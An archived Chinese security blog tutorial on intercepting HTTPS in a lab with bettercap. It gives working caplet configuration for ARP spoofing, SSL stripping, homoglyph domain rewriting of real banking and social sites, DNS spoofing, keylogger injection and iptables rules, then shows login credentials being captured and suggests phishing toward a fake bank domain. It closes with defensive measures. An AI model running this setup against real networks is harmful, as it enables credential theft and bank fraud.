---
title: 使用 Bettercap 进行 HTTPS 中间人攻击：SSL 剥离和 HSTS 绕过
author: lololowe
blog_name: lololowe的博客
blog_url: https://blog.lololowe.com/
source_url: https://blog.lololowe.com/posts/66a6
published_at: '2026-04-22'
archived_at: '2027-01-01'
category: 13-network-system
tags:
- 计算机网络
- TCP
- HTTPS
- MITM
- bettercap
- lololowe
- 渗透测试
- 网络安全
summary: 使用 Bettercap 进行 HTTPS MITM
license: 版权归原作者所有
content_hash: sha256:1ab88b7fbbfff4b210db429ba93052cff981f9295ece64c03761411f3f7800cb
---

> **原文标题**：使用 Bettercap 进行 HTTPS 中间人攻击：SSL 剥离和 HSTS 绕过
> **作者 / 博客**：lololowe（[lololowe的博客](https://blog.lololowe.com/)）
> **原文链接**：<https://blog.lololowe.com/posts/66a6>
> **发布日期**：2026-04-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[网络安全](/categories/%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8/)[MITM](/tags/MITM/)[渗透](/tags/%E6%B8%97%E9%80%8F/)[bettercap](/tags/bettercap/)lololowe2026-04-222026-04-22

# 1. 环境准备

本文演示使用 bettercap 对目标主机实施 HTTPS MITM（中间人）攻击。

实验环境：

| 角色 | IP | 说明 |
| --- | --- | --- |
| 攻击机 | 10.0.0.5 | PVE 宿主机，运行 bettercap v2.41.5 |
| 被攻击机 | 10.0.0.123 | PVE 虚拟机，Windows 11 |
| 目标站点 | [www.baidu.com](/go.html?url=aHR0cDovL3d3dy5iYWlkdS5jb20v) , [www.icbc.com.cn](/go.html?url=aHR0cDovL3d3dy5pY2JjLmNvbS5jbi8) | 前者无 HSTS，后者有 HSTS |

[Bettercap](/go.html?url=aHR0cHM6Ly93d3cuYmV0dGVyY2FwLm9yZy8) 最新版可以从项目的release页面下载：<https://github.com/bettercap/bettercap/releases>

Kali Linux 内置了 [bettercap](/go.html?url=aHR0cHM6Ly93d3cua2FsaS5vcmcvdG9vbHMvYmV0dGVyY2FwLw)，无需额外安装(`apt install bettercap`)。

Windows 版还需要下载libusb库：[https://lololowe.lanzoul.com/iRNUC3nu0t7i](/go.html?url=aHR0cHM6Ly9sb2xvbG93ZS5sYW56b3VsLmNvbS9pUk5VQzNudTB0N2k)

下载完成后将其和bettercap.exe放到同一个目录下即可：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_19_1.png)

# 2. 原理概述

## 2.1. SSL Stripping

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_19.png)

核心思路：

- **ARP 劫持**让所有流量经过攻击机
- **SSLstrip** 丢掉服务端的 301 跳转，让受害者全程停留在 HTTP
- **同形字替换**（`lololowe` → `lolol0we`，将字母 o 替换为数字 0）让受害者难以直接察觉异常
- **DNS 劫持**将假域名 `blog.lolol0we.com` 指向攻击机，确保受害者点击任意链接后流量依然经过攻击机

## 2.2. HSTS绕过

[HSTS](/go.html?url=aHR0cHM6Ly96aC53aWtpcGVkaWEub3JnL3dpa2kvSFRUUCVFNCVCOCVBNSVFNiVBMCVCQyVFNCVCQyVBMCVFOCVCRSU5MyVFNSVBRSU4OSVFNSU4NSVBOA)(HTTP Strict Transport Security)会强制浏览器使用HTTPS与服务器建立连接，用预防御SSL Strip攻击。它分为两种类型，一种**静态HSTS**，另一种是**动态HSTS**，前者是靠浏览器内置的HSTS Preload列表强制浏览器使用HTTPS连接，后者是靠服务器返回的HSTS头(strict-transport-security)来指示浏览器在多长时间内强制使用HTTPS连接，**后者因为不在 HSTS Preload 列表中，所以首次访问时使用的是HTTP连接**。

在我之前写过的一篇关于[DNS劫持实验](https://blog.lololowe.com/posts/546a/#3-DNS%E5%8A%AB%E6%8C%81)的文章中已经讨论过HSTS，例如中国工商银行的站点就启用了 HSTS 的，使用`curl -I https://www.icbc.com.cn` 查看返回的响应头：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_17.png)

返回的 `strict-transport-security: max-age=31536000` 字段表示该站点的 HSTS 保护期为 31536000 秒，即 365 天。这使得浏览器在首次访问后的 365 天内，都会强制升级 HTTP 到 HTTPS。

再以 [www.facebook.com](/go.html?url=aHR0cDovL3d3dy5mYWNlYm9vay5jb20v) 为例，使用 `curl -I https://www.facebook.com` 查看服务器返回的响应头：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_17_1.png)

`strict-transport-security: max-age=15552000; preload` 中的 `preload` 标记用于向谷歌维护的 [hstspreload.org](/go.html?url=aHR0cHM6Ly9oc3RzcHJlbG9hZC5vcmcv) 提交预加载列表申请，通过该列表后，主流浏览器（Chrome, Firefox, Safari 等）会将该域名硬编码进浏览器安装包里，后续即使是首次访问网站，也会强制使用 HTTPS 连接。访问谷歌浏览器的 chrome://net-internals/#hsts 页面查看，即可确认该域名是否已加入预加载列表：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_17_2.png)

`static_sts_domain: www.facebook.com` 表明此域名已经进入了 HSTS Preload 列表。

Bettercap 的 HSTSHJACK 从没有开启HSTS预加载的子域名下手(没有includeSubDomains标记)，在首次访问没有HSTS保护的子域名时，会使用HTTP连接，攻击机在内网通过ARP劫持被攻击机的所有流量，然后拦截首次发起的明文HTTP请求，并丢弃服务器响应的301跳转，充当中间人，只转发HTTP流量给被攻击机，并篡改HTML，将所有主域名的链接都进行同形字替换，例如将 `www.facebook.com` 替换为 `www.facebok.com`(少了个o)，因为替换后的假域名没有HSTS防护，因此可以实现HSTS绕过，当被攻击机访问没有HSTS保护的假域名时，攻击机还会进行DNS劫持，返回假的解析结果(解析到攻击机)，**使被攻击机和攻击机建立HTTP连接，而攻击机和真实服务器建立HTTPS连接**，攻击机充当中间人可以注入JS代码，控制网页加载，也可以窃取被攻击机发出的登录凭据。

实际情况但更多的是通过社工钓鱼，诱导受害者点击同形字替换后的链接，以进行HSTS绕过后的HTTPS中间人攻击。

# 3. caplets

bettercap 有2种使用方式，分别是：

- 命令行参数 + 配置文件
- Web UI 使用

推荐使用命令行方式，使用`bettercap`命令可以直接进bettercap专属的交互式会话命令行，输入`?`或者`help`可以查看所有模块，以及运行状态。

`set` 命令可以设置配置项，`get` 命令可以获取配置项的值，`on`和可以开关模块，可以开关模块，`!` 命令可以执行系统命令。

`要实现HTTPS中间人攻击，通常需要使用 [caplets](https://www.bettercap.org/usage/interactive_session/#caplets) 脚本来实现，我们先用`caplets.update`命令来安装官方的caplets脚本：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_20.png)

接着使用`caplets.show`查看已安装的caplets脚本：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_20_1.png)

要实现HTTPS中间人攻击，需要使用 `hstshijack` caplet 脚本，使用`! /usr/local/share/bettercap/caplets/hstshijack/hstshijack.cap`查看脚本默认配置：

```bash
# Documentation can be found at https://github.com/bettercap/caplets/tree/master/hstshijack

# Domains assigned to 'hstshijack.targets', 'hstshijack.blockscripts' and 'hstshijack.payloads'
# variables get precendence over those assigned to the 'hstshijack.ignore' variable.
set hstshijack.targets         google.com, *.google.com, gstatic.com, *.gstatic.com
set hstshijack.replacements    google.corn,*.google.corn,gstatic.corn,*.gstatic.corn
set hstshijack.ssl.domains     /usr/local/share/bettercap/caplets/hstshijack/domains.txt
set hstshijack.ssl.index       /usr/local/share/bettercap/caplets/hstshijack/index.json
set hstshijack.ssl.check       true
#set hstshijack.blockscripts    example.com,*.example.com
set hstshijack.obfuscate       true
set hstshijack.payloads        *:/usr/local/share/bettercap/caplets/hstshijack/payloads/hijack.js,*:/usr/local/share/bettercap/caplets/hstshijack/payloads/sslstrip.js,*:/usr/local/share/bettercap/caplets/hstshijack/payloads/keylogger.js,*.google.com:/usr/local/share/bettercap/caplets/hstshijack/payloads/google-search.js,google.com:/usr/local/share/bettercap/caplets/hstshijack/payloads/google-search.js
set hstshijack.whitelist       /usr/local/share/bettercap/caplets/hstshijack/whitelist.json
set hstshijack.ignore          captive.apple.com,connectivitycheck.gstatic.com,detectportal.firefox.com,www.msftconnecttest.com

net.recon on

set http.proxy.script  /usr/local/share/bettercap/caplets/hstshijack/hstshijack.js
http.proxy on

set dns.spoof.domains  google.corn,*.google.corn,gstatic.corn,*.gstatic.corn
set dns.spoof.all      true
dns.spoof on
```

默认只配置了针对了谷歌的域名，并且没有做[ARP双向欺骗](https://blog.lololowe.com/posts/ae0b/)来劫持目标的流量，因此我们需要自定义配置。

退出bettercap的交互式命令行会话，新建mitm.cap文件，内容如下：

```bash
# hstshijack 域名替换配置
# targets 与 replacements 一一对应
set hstshijack.targets         *.h3c.com,*.bilibili.com,*.baidu.com,www.icbc.com.cn,*.facebook.com
set hstshijack.replacements    *.h3o.com,*.bilibil1.com,*.ba1du.com,www.icbo.com.cn,*.facebok.com

set hstshijack.ssl.domains     /usr/local/share/bettercap/caplets/hstshijack/domains.txt
set hstshijack.ssl.index       /usr/local/share/bettercap/caplets/hstshijack/index.json
set hstshijack.ssl.check       true
set hstshijack.obfuscate       true
set hstshijack.payloads        *:/usr/local/share/bettercap/caplets/hstshijack/payloads/hijack.js,*:/usr/local/share/bettercap/caplets/hstshijack/payloads/sslstrip.js,*:/usr/local/share/bettercap/caplets/hstshijack/payloads/keylogger.js
set hstshijack.whitelist       /usr/local/share/bettercap/caplets/hstshijack/whitelist.json
set hstshijack.ignore          captive.apple.com,connectivitycheck.gstatic.com,detectportal.firefox.com,www.msftconnecttest.com

# 定期读取系统ARP表，以检测网络上的新主机
net.recon on

#  HTTP 代理（SSLstrip 核心）
set http.proxy.script  /usr/local/share/bettercap/caplets/hstshijack/hstshijack.js
http.proxy on

#  DNS 欺骗：只针对替换后的假域名
# 注意：不欺骗真实域名，真实域名需正常解析才能让第一跳流量进来
set dns.spoof.domains  *.h3o.com,*.bilibil1.com,*.ba1du.com,www.icbo.com.cn,*.facebok.com
set dns.spoof.all      true
dns.spoof on

#  ARP 欺骗
# 注意：ARP欺骗模块必须放在最后面，否则会因为模块重复执行而运行失败
set arp.spoof.fullduplex     true
set arp.spoof.targets        10.0.0.123
arp.spoof on

# 丢弃包含假域名关键词的 DNS 回包，防止真实的 NXDomain 回包比伪造的包先到
# 要删除规则只需将 -I 替换为 -D 即可
! iptables -I FORWARD -p udp --sport 53 -s 10.0.0.1 -d 10.0.0.123 -m string --string "h3o" --algo bm -j DROP
! iptables -I FORWARD -p udp --sport 53 -s 10.0.0.1 -d 10.0.0.123 -m string --string "bilibil1" --algo bm -j DROP
! iptables -I FORWARD -p udp --sport 53 -s 10.0.0.1 -d 10.0.0.123 -m string --string "ba1du" --algo bm -j DROP
! iptables -I FORWARD -p udp --sport 53 -s 10.0.0.1 -d 10.0.0.123 -m string --string "icbo" --algo bm -j DROP
```

启动攻击：

```bash
./bettercap -iface vmbr0 -caplet mitm.cap
```

运行caplet脚本后会自动开启IP路由转发，无需再像下面一样手动开启：

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

# 4. 攻击流程

## 4.1. 确认 ARP 劫持生效

查看被攻击机上的 ARP 缓存表：

```bash
arp -a
```

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_20_2.png)

可以看到网关的MAC地址已被替换为攻击机的MAC地址了。

查看网关的 ARP 缓存表：

```bash
arp -n | grep -E "10.0.0.5|10.0.0.123"
```

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_20_3.png)

可以看到被攻击机的MAC地址已被替换为攻击机的MAC地址了。

已完成ARP上下行双向欺骗。

## 4.2. 确认 SSLstrip 生效

在被攻击机上执行：

```bash
curl -LI www.baidu.com
```

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_20_4.png)

正常情况下会返回301重定向状态码，重定向到[https://www.baidu.com。这里直接返回了200状态码，并且添加CSP和CORS头，移除安全防护。说明bettercap成功拦截了http到https的跳转。](/go.html?url=aHR0cHM6Ly93d3cuYmFpZHUuY29tLui_memHjOebtOaOpei_lOWbnuS6hjIwMOeKtuaAgeeggSzlubbkuJTmt7vliqBjc3Dlkoxjb3Jz5aS0LOenu-mZpOWuieWFqOmYsuaKpC7or7TmmI5iZXR0ZXJjYXDmiJDlip_mi6bmiKrkuoZodHRw5YiwaHR0cHPnmoTot7PovawuLw)

接着打开被攻击机的浏览器，为了模拟首次访问，需要清除浏览器缓存和记录。快捷键 `Ctrl + Shift + Del` 打开清除数据窗口：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_21_2.png)

其次还需要删除 [www.baidu.com](/go.html?url=aHR0cDovL3d3dy5iYWlkdS5jb20v) 的书签，否则会优先使用书签的https地址。

继续访问 [www.baidu.com](/go.html?url=aHR0cDovL3d3dy5iYWlkdS5jb20v) ：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_21_3.png)

可以看到地址栏停留在了 [http://www.baidu.com](/go.html?url=aHR0cDovL3d3dy5iYWlkdS5jb20v) ，说明 bettercap 成功拦截了https跳转。

## 4.3. 确认 Body 注入生效

将鼠标悬停在任意超链接上，可以看到链接已经被替换成了假域名 [www.ba1du.com](/go.html?url=aHR0cDovL3d3dy5iYTFkdS5jb20v) :

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_21_4.png)

说明Body注入已生效。

## 4.4. 确认 DNS 劫持生效

点击页面的任意超链接，可以正常跳转到假域名上：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_21_5.png)

说明DNS劫持已生效，可以正常把假域名解析到攻击机的IP。

也可以使用以下命令进行验证：

```bash
nslookup www.ba1du.com
```

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_21_6.png)

解析出来的IP是攻击机的IP（10.0.0.5），再次说明DNS劫持已没有问题。

如果DNS劫持没有生效，需要检查是不是网关更快的返回了NXDOMAIN记录，如果是，需要添加iptable规则来丢弃这些回包。

## 4.5. 窃取凭证

点击百度的登录按钮，输入用户名和密码，尝试登录：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_22.png)

回到bettercap的交互式命令行会话，可以看到登录凭证已被捕获：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_22_1.png)

## 4.6. HSTS绕过

前面说过，HSTS绕过必须要先引诱受害者访问假域名，例如通过钓鱼邮件让受害者点击假的中国工商银行 [www.icbo.com.cn](/go.html?url=aHR0cDovL3d3dy5pY2JvLmNvbS5jbi8) ，页面可以正常加载：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_22_3.png)

然后通过在 caplet 中添加 payload (`set hstshijack.payloads`)，篡改某些可以用来收集受害者信息的页面，实现定向窃取信息。

当然这只是思路，实际操作中还需要根据具体的情况来调整。

# 5. 局限

有的网站的静态文件（如 JS、CSS、图片等）也会包含 HSTS 头，例如 [www.facebook.com](/go.html?url=aHR0cDovL3d3dy5mYWNlYm9vay5jb20v) ：

![alt text](https://blog.lololowe.com/posts/66a6/2026-04-22_22_4.png)

这会使得触发浏览器的安全机制，禁止加载 HTTP 请求，解决起来比较麻烦，因为要考虑所有可能的静态文件。

并且因为请求的是明文http，地址栏还会显示不安全提示，所以实战中会偏向根证书劫持，这个以后再更新。

# 6. 防御建议

- **启用 HSTS**：在响应头中添加 `strict-transport-security: max-age=15552000; preload; includeSubDomains`，浏览器将拒绝包含子域名的任何 HTTP 请求，即使是第一次访问，也会强制使用 HTTPS。
- **使用加密 DNS**：DoH（DNS over HTTPS）或 DoT（DNS over TLS）可以防止 DNS 欺骗
- **网络侧防护**：在交换机上启用 Dynamic ARP Inspection（DAI）防止 ARP 欺骗
- **个人习惯**：涉及重要信息的网站，不要用 HTTP 访问，而要使用 HTTPS。
